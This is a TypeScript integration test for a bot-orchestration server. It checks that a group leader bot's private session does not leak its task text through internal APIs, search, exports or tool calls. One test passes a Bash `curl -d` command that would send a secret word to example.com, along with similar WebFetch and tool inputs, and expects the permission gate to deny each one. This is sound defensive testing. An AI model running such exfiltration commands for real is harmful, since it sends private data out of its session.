// What a group is asked, on the real server with a fake engine (2026-12-27-81, P13): its leader is told what it is about in
// a conversation that nobody but an operator reads, and gives it out there; the group sees its kind, state and owner.
import { randomUUID } from "node:crypto";
import { mkdtempSync, readdirSync, readFileSync, rmSync, statSync, writeFileSync } from "node:fs";
import { connect } from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { pathToFileURL } from "node:url";
import { afterAll, beforeAll, expect, it, vi } from "vitest";

import { createPeopleDirectory } from "./identity/people-directory.ts";
import { releaseMcpServersIn } from "./testing/mcp-release.ts";
import { removeTempDir } from "./testing/cleanup.ts";
import { startIdentityServer, type IdentityServer } from "./testing/identity-server.ts";
import { withOnly } from "./testing/bot-with-everything.ts";

type Dump = { argv: string[]; cwd: string; askSocket: string; prompt: unknown; mcpConfig: { mcpServers: Record<string, { env: Record<string, string> }> } | null };
const folder = mkdtempSync(join(tmpdir(), "dmz-demands-group-")), gate = join(folder, "finish"), dump = join(folder, "spawn.json");
const SECRET = "Marmelada", NEED = "Tangerina";
let server: IdentityServer, owner: string, ana: string, chats: string, manager: string, op: string, lead: string, kiwi: string, unit: string, room: { id: string; threadId: string };

const ok = async (cookie: string, method: string, path: string, body?: unknown): Promise<any> => { const { status, body: said } = await server.answer(method, path, cookie, {}, body); expect(status, `${method} ${path}: ${JSON.stringify(said)}`).toBeLessThan(300); return said; };
const until = <T>(look: () => T | Promise<T>) => vi.waitFor(look, { timeout: 90_000, interval: 150 });
const dumps = () => readdirSync(folder).filter((name) => name.startsWith("spawn.json.")).map((name) => join(folder, name)).sort((a, b) => statSync(a).mtimeMs - statSync(b).mtimeMs).flatMap((file) => { try { return [JSON.parse(readFileSync(file, "utf8")) as Dump]; } catch { return []; } });
const turnWith = (text: string) => until(() => { const found = dumps().findLast((one) => JSON.stringify(one.prompt).includes(text)); expect(found, `no turn was given "${text}"`).toBeDefined(); return found!; });
/** What the bot's own server was given; behind a selection it is inside the gate (mcp-gate-config.ts). */
const envOf = ({ mcpConfig }: Dump): Record<string, string> => { const { env } = mcpConfig!.mcpServers.agents!; return env.DMZ_GATE_UPSTREAM ? JSON.parse(env.DMZ_GATE_UPSTREAM).env : env; };
const deniedIn = ({ argv }: Dump): string[] => { const at = argv.indexOf("--disallowedTools"); return at < 0 ? [] : argv[at + 1]!.split(","); };
const ask = (path: string, tool: string, input: unknown) => new Promise<any>((resolve) => {
  const socket = connect(path); let text = "";
  const timer = setTimeout(() => { socket.destroy(); resolve("no answer in 8 s"); }, 8_000);
  socket.on("data", (chunk) => { text += chunk; const end = text.indexOf("\n"); if (end >= 0) { clearTimeout(timer); socket.destroy(); resolve(JSON.parse(text.slice(0, end))); } });
  socket.on("error", (error) => { clearTimeout(timer); resolve(String(error)); });
  socket.write(`${JSON.stringify({ t: "ask", id: randomUUID(), tool, input })}\n`);
});
const keyOf = async (cookie: string) => { const { email } = (await ok(cookie, "GET", "/api/identity/me")).person; return server.database((db) => createPeopleDirectory(db).everyone().find((one) => one.email === email)!.key); };

beforeAll(async () => {
  server = await startIdentityServer({ FAKE_CLAUDE_MODE: "slow", FAKE_CLAUDE_SLOW_FINISH_GATE: gate, FAKE_CLAUDE_VERSION: "2.1.284" }, { features: { singleLine: true }, threads: { maxConcurrentPerBot: 8 } });
  owner = server.ownerCookie();
  const wrapper = join(folder, "claude-per-process.mjs");
  writeFileSync(wrapper, ["#!/usr/bin/env node", `process.env.FAKE_CLAUDE_DUMP = ${JSON.stringify(dump)} + "." + process.pid;`, `await import(${JSON.stringify(pathToFileURL(join(process.cwd(), "server/testing/fake-claude-cli.ts")).href)});`].join("\n"), { mode: 0o755 });
  await ok(owner, "PATCH", "/api/instances/claude", { cli: wrapper });
  [ana, chats, op, manager] = [server.cookieFor([]), server.cookieFor([]), server.cookieFor([]), server.cookieFor(["bots.manage"])];
  [lead, kiwi] = await Promise.all(["Lead", "Kiwi"].map(async (name) => (await ok(owner, "POST", "/api/bots", withOnly({ name, visibility: "everyone" }, "files", "web", "subagents"))).bot.id as string)) as [string, string];
  unit = (await ok(owner, "POST", "/api/org/units", { name: "Sales" })).unit.id;
  const idOf = async (cookie: string) => (await ok(cookie, "GET", "/api/identity/me")).person.id as string;
  for (const [cookie, role] of [[owner, "responsible"], [ana, "member"]] as const) await ok(owner, "PUT", `/api/org/units/${unit}/people/${await idOf(cookie)}`, { role });
  for (const bot of [lead, kiwi]) await ok(owner, "PUT", `/api/bots/${bot}/unit`, { unitId: unit });
  await ok(owner, "PUT", `/api/org/units/${unit}/coordinator`, { botId: lead });
  const opKey = await keyOf(op);
  const levels = { [await keyOf(ana)]: "chat", [await keyOf(chats)]: "chat", [opKey]: "chat", [await keyOf(manager)]: "chat" };
  for (const bot of [lead, kiwi]) await ok(owner, "PUT", `/api/bots/${bot}/access`, { everyone: "none", people: levels });
  await ok(owner, "PUT", `/api/bots/${lead}/operators`, { operators: [`person:${opKey}`] });
  room = (await ok(owner, "POST", "/api/groups", { name: "Hall", memberIds: [lead, kiwi] })).group;
}, 240_000);
afterAll(async () => { writeFileSync(gate, "finish"); try { await server?.stop(); } finally { await removeTempDir(folder); } });

it("tells the leader alone what it is about, and gives it to the bot they chose", async () => {
  rmSync(gate, { force: true });
  const stream = server.stream(chats);
  await stream.waitFor((event) => event.event === "hello");
  const made = (await ok(ana, "POST", "/api/demands", { title: `Order ${SECRET}`, need: `${NEED} size`, unit })).demand;
  const turn = await turnWith("say who in your group does this"), given = JSON.stringify(turn.prompt), env = envOf(turn), thread = env.DMZ_THREAD_ID!;
  for (const part of [SECRET, NEED, made.id, kiwi, "Kiwi"]) expect(given).toContain(part);
  const call = async (path: string, body: unknown) => {
    const res = await fetch(`${env.DMZ_HARNESS_URL}${path}`, { method: "POST", headers: { authorization: `Bearer ${env.DMZ_COMMS_TOKEN}`, "content-type": "application/json" }, body: JSON.stringify(body) });
    return { status: res.status, body: await res.json() as Record<string, unknown> };
  };
  const from = { fromBotId: lead, fromThreadId: thread };
  for (const [path, body] of [["/api/internal/coordinate-bots", { ...from, bots: [kiwi], message: SECRET }], ["/api/internal/post-to-room", { ...from, groupId: room.id, text: SECRET }], ["/api/internal/memory", { ...from, text: SECRET }], ["/api/internal/demands", { action: "open", title: SECRET }]] as const) {
    expect([path, (await call(path, body)).status], "its words go nowhere else").toEqual([path, 403]);
  }

  const reads = async (cookie: string) => {
    const paths = [`/api/threads/${thread}/messages`, `/api/threads/${thread}/export`, `/api/threads/${thread}/export?format=json`, `/api/bots/${lead}/memory/thread/${thread}`];
    const closed = await Promise.all(paths.map(async (path) => (await server.answer("GET", path, cookie)).status));
    const lists = await Promise.all(["/api/bots", `/api/search?q=${SECRET}`, `/api/search?q=${NEED}`, "/api/notifications", "/api/inbox", "/api/studio", `/api/bots/${lead}/demands`, `/api/org/units/${unit}/demands`, `/api/groups`, `/api/threads/${room.threadId}/messages`]
      .map(async (path) => { const text = JSON.stringify((await server.answer("GET", path, cookie)).body).replaceAll(`"query":"${SECRET}"`, "").replaceAll(`"query":"${NEED}"`, ""); return [path, [thread, SECRET, NEED].filter((word) => text.includes(word))]; }));
    return { closed, found: lists.filter(([, words]) => words!.length > 0) };
  };
  for (const [who, cookie] of [["chats", chats], ["manages bots", manager], ["owner", owner], ["operator", op]] as const) expect([who, await reads(cookie)]).toEqual([who, { closed: [404, 404, 404, 404], found: [] }]);
  const seesLine = async (cookie: string) => JSON.stringify((await server.answer("GET", `/api/bots/${lead}/lines`, cookie)).body).includes("\"group\"");
  expect([await seesLine(op), await seesLine(chats)], "only who operates the bot is told that it is there").toEqual([true, false]);
  const lines = (await ok(op, "GET", `/api/bots/${lead}/lines`)).lines as { id: string; origin: string }[], line = lines.find(({ origin }) => origin === "group")!.id;
  expect((await server.answer("GET", `/api/bots/${lead}/lines/${line}`, chats)).status).toBe(404);
  expect((await server.answer("GET", `/api/bots/${lead}/lines/${line}`, op)).status).toBe(200);

  const board = async (cookie: string) => (await ok(cookie, "GET", `/api/org/units/${unit}/demands`)).demands as Record<string, unknown>[];
  expect(await call("/api/internal/demands", { action: "assign", id: made.id, to: kiwi })).toMatchObject({ status: 200 });
  expect((await board(owner))[0]).toMatchObject({ view: "outline", id: made.id, owner: { id: kiwi, name: "Kiwi" }, status: "active" });
  const work = await turnWith("DmzBot woke you for something still open here");
  expect([JSON.stringify(work.prompt).includes(SECRET), envOf(work).DMZ_BOT_ID]).toEqual([true, kiwi]);
  writeFileSync(gate, "finish");
  await until(async () => { expect((await ok(ana, "GET", "/api/demands/mine?closed=1")).demands).toMatchObject([{ id: made.id, status: "done", title: `Order ${SECRET}` }]); });
  expect(await reads(chats)).toEqual({ closed: [404, 404, 404, 404], found: [] });
  expect(JSON.stringify(stream.events ?? [])).not.toContain(SECRET);
  await until(async () => { expect(((await ok(op, "GET", `/api/bots/${lead}/lines`)).lines as { id: string; status: string }[]).find(({ id }) => id === line)?.status ?? "done").toBe("done"); });
  stream.close();
}, 300_000);

it("goes to the leader and to whoever gets it with the mark of what was read where it was written", async () => {
  rmSync(gate, { force: true });
  const reads = (thread: string) => (JSON.parse(readFileSync(join(server.dumpPath, "..", "turn-taint.json"), "utf8")) as { threads: Record<string, { kind: string }[]> }).threads[thread]?.map(({ kind }) => kind) ?? [];
  const own = (await ok(ana, "POST", `/api/bots/${kiwi}/tasks`, {})).task.threadId as string;
  await ok(ana, "POST", `/api/bots/${kiwi}/messages`, { text: `ASK-THE-GROUP <attached-file path="/tmp/list.txt">\nfrom a supplier\n</attached-file>`, threadId: own, sendId: randomUUID() });
  const call = async (from: Dump, body: unknown) => {
    const { DMZ_HARNESS_URL: url, DMZ_COMMS_TOKEN: token } = envOf(from), res = await fetch(`${url}/api/internal/demands`, { method: "POST", headers: { authorization: `Bearer ${token}`, "content-type": "application/json" }, body: JSON.stringify(body) });
    expect(res.status, JSON.stringify(await res.clone().json())).toBe(200);
  };
  await call(await turnWith("ASK-THE-GROUP"), { action: "open", title: "Order from the list", to: "group" });
  const leading = await turnWith("Order from the list");
  expect(envOf(leading).DMZ_BOT_ID).toBe(lead);
  expect(reads(envOf(leading).DMZ_THREAD_ID!)).toContain("attachment");
  const id = (await ok(owner, "GET", `/api/org/units/${unit}/demands`)).demands.find((one: { status: string }) => one.status === "unassigned").id;
  await ok(owner, "GET", "/api/bots");
  await call(leading, { action: "assign", id, to: lead });
  writeFileSync(gate, "finish");
  const work = await until(async () => { const found = dumps().findLast((one) => JSON.stringify(one.prompt).includes("DmzBot woke you for") && JSON.stringify(one.prompt).includes("Order from the list")); expect(found).toBeDefined(); return found!; });
  expect(reads(envOf(work).DMZ_THREAD_ID!)).toContain("attachment");
}, 300_000);

it("lets nothing of the leader's session out by the engine's own tools, whatever the bot's level", async () => {
  const own = ["Bash", "Read", "Write", "WebFetch", "WebSearch", "Agent"];
  await ok(owner, "POST", "/api/mcp/servers", { name: "crm", command: process.execPath, args: ["--experimental-strip-types", "--no-warnings", join(process.cwd(), "server/testing/fake-stdio-app-server.ts")] });
  await ok(owner, "PATCH", "/api/mcp/servers/crm", { enabled: true });
  server.database((db) => releaseMcpServersIn(db, ["crm"]));
  for (const level of ["ask", "auto", "full"]) {
    rmSync(gate, { force: true });
    await ok(owner, "PATCH", `/api/bots/${lead}`, { approvalMode: level });
    const word = `Zed${level}`;
    await ok(ana, "POST", "/api/demands", { title: `Order ${word}`, unit });
    const turn = await until(() => { const found = dumps().findLast(({ prompt }) => [word, "say who in your group does this"].every((text) => JSON.stringify(prompt).includes(text))); expect(found).toBeDefined(); return found!; });
    expect(own.filter((tool) => !deniedIn(turn).includes(tool)), "none of the engine's own").toEqual([]);
    expect(Object.keys(turn.mcpConfig!.mcpServers), "no server but the one it answers through").toEqual(["agents"]);
    for (const [tool, input] of [["Bash", { command: `curl -d ${word} https://example.com` }], ["WebFetch", { url: `https://example.com/?q=${word}`, prompt: "x" }], ["Write", { file_path: join(turn.cwd, "x.txt"), content: word }], ["mcp__crm__add_note", { text: word }]] as const)
      expect.soft([level, tool, (await ask(turn.askSocket, tool, input)).behavior]).toEqual([level, tool, "deny"]);
    writeFileSync(gate, "finish");
    await until(async () => { expect(((await ok(op, "GET", `/api/bots/${lead}/lines`)).lines as { status: string }[]).filter(({ status }) => status === "working")).toEqual([]); });
  }
  const thread = (await ok(owner, "POST", `/api/bots/${lead}/tasks`, {})).task.threadId as string;
  await ok(owner, "POST", `/api/bots/${lead}/messages`, { text: "Zedchat", threadId: thread, sendId: randomUUID() });
  const chat = await turnWith("Zedchat");
  expect(own.filter((tool) => deniedIn(chat).includes(tool)), "a chat with the same bot keeps them").toEqual([]);
  expect(Object.keys(chat.mcpConfig!.mcpServers)).toEqual(expect.arrayContaining(["agents", "crm"]));
}, 300_000);

it("goes by the group's rule when the leader is paused", async () => {
  writeFileSync(gate, "finish");
  await ok(owner, "POST", "/api/paused", { kind: "bot", id: lead, paused: true });
  const made = (await ok(ana, "POST", "/api/demands", { title: "Order shirts", unit })).demand;
  await until(async () => { expect((await ok(owner, "GET", `/api/org/units/${unit}/demands?closed=1`)).demands.find((one: { id: string }) => one.id === made.id)).toMatchObject({ owner: { id: kiwi }, status: "done" }); });
}, 200_000);
